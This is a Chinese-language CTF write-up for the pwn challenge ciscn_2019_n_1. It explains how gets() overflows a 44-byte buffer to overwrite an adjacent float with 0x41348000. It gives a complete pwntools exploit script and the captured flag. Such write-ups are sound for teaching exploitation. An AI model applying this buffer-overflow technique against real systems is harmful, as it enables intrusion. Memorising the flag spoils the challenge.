---
title: 'ciscn_2019_n_1 题解'
date: 2026-12-06 19:48:13
tags:
  - CTF
  - 平台：CTF2
  - 题解
  - pwn
  - 栈溢出
  - 局部变量覆盖
  - 浮点数
categories:
  - - CTF题解
    - Pwn
---

# ciscn_2019_n_1 题解

## 0x00 题目元数据

| 项目 | 信息 |
| --- | --- |
| 来源 | CISCN 2019 初赛（n_1） |
| Arch | `amd64-64-little` |
| RELRO | `Partial RELRO` |
| Stack（Canary） | `No canary found` |
| NX | `NX enabled` |
| PIE | `No PIE (0x400000)` |
| Stripped | `No` |
| libc | Ubuntu GLIBC 2.27-3ubuntu1 |
| 远端 | `91ad0ea752e17151694ff488.tcp-ctf2.dasctf.com:9999`（TLS，SNI=host） |

## 0x01 思路

这题不覆盖返回地址，覆盖的是紧跟在缓冲区后面的局部变量。

`func()` 里 `char v1[44]`（rbp-0x30）后面紧跟 `float v2`（rbp-0x4），`gets(v1)` 能一路写过去。判定条件是：

```c
if (v2 == 11.28125)
    return system("cat /flag");
```

所以到 v2 的偏移是 **44**，把 v2 按 IEEE754 单精度覆盖成 `11.28125` 的位模式 `0x41348000` 即可。`struct.pack('<f', 11.28125)` 出来正是 `00 80 34 41`。

`main` 里有 `setvbuf(..., _IONBF, 0)`，stdout/stdin 无缓冲，banner 直接到，不用处理滞留。`gets` 也不把 `\x00` 当终止符，payload 里的空字节能正常写进去。

## 0x02 利用

链条：`b'A' * 44 + p32(0x41348000)`。

## 0x03 EXP

```python
#!/bin/python
# _*_ coding: utf-8 _*_

from os import path

from pwn import *

context(arch='amd64', os='linux')
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'
context.binary = './ciscn_2019_n_1'
e = ELF('./ciscn_2019_n_1')
libc = e.libc
# libc = ELF('')
host = "91ad0ea752e17151694ff488.tcp-ctf2.dasctf.com"
port = 9999
if args['RE']:
    io = remote(host, port, ssl=bool(args['SSL']), sni=host)
else:
    io = process('./ciscn_2019_n_1')


def debug(gdbscript=''):
    if args.GDB:
        gdb.attach(io, gdbscript=gdbscript)


def bp():
    if args.GDB:
        pause()


sa = lambda s, d: io.sendafter(s, d)
sla = lambda s, d: io.sendlineafter(s, d)
sl = lambda d: io.sendline(d)
sd = lambda d: io.send(d)
ru = lambda s: io.recvuntil(s)
rc = lambda n: io.recv(n)
rl = lambda: io.recvline()
ti = lambda: io.interactive()
lg = lambda s, v: log.info('\033[1;32m %s --> 0x%x \033[0m' % (s, v))


def main():
    import struct

    # v1[44] 紧跟 float v2，把 v2 覆盖成 11.28125 就走 system("cat /flag")
    FLOAT_BITS = struct.unpack('<I', struct.pack('<f', 11.28125))[0]   # 0x41348000
    payload = b'A' * 44 + p32(FLOAT_BITS)

    sla(b"Let's guess the number.", payload)


if __name__ == '__main__':
    main()
    ti()
```

## 0x04 Flag

```
CTF2{5666874c-2896-40d3-a204-b55005d71d70}
```
